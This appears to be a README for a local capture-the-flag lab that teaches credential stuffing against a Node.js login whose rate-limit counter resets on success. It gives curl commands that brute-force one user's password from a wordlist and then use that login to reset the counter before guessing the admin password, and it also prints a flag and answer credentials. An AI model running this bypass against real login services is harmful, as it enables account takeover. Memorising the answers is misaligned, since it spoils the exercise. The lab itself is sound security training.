# Login Cred Stuffing — Hard (Counter Resets on Success)
**Port:** 10003 | **Stack:** Node.js

## Real-World Context
Dec 2024 fintech bug bounty writeup: "I found the rate-limiting kicked in after five failures [but] there was no delay between attempts — meaning a success resets the counter."

## Objective
IP is taken from the real socket (no header bypass). But a successful login resets the attempt counter. Use `alice` (easy password, in wordlist) to reset, then pivot to `admin`.
Flag: `FLAG{cred_stuffing_hard_ok}`

## How to Run
`./run.sh` → port 10003

## Curl Hints
```bash
# 1. Find alice's password (it's in the wordlist)
while read pw; do
  r=$(curl -s -X POST http://localhost:10003/login -d "username=alice&password=$pw")
  echo "$r" | grep -q "Welcome, alice" && echo "alice pw: $pw" && break
done < ../../wordlists/passwords.txt

# 2. Use alice's success to reset counter, then try admin
curl -s -X POST http://localhost:10003/login -d "username=alice&password=sunshine99"
curl -s -X POST http://localhost:10003/login -d "username=admin&password=Tr0ub4dor%263"
```
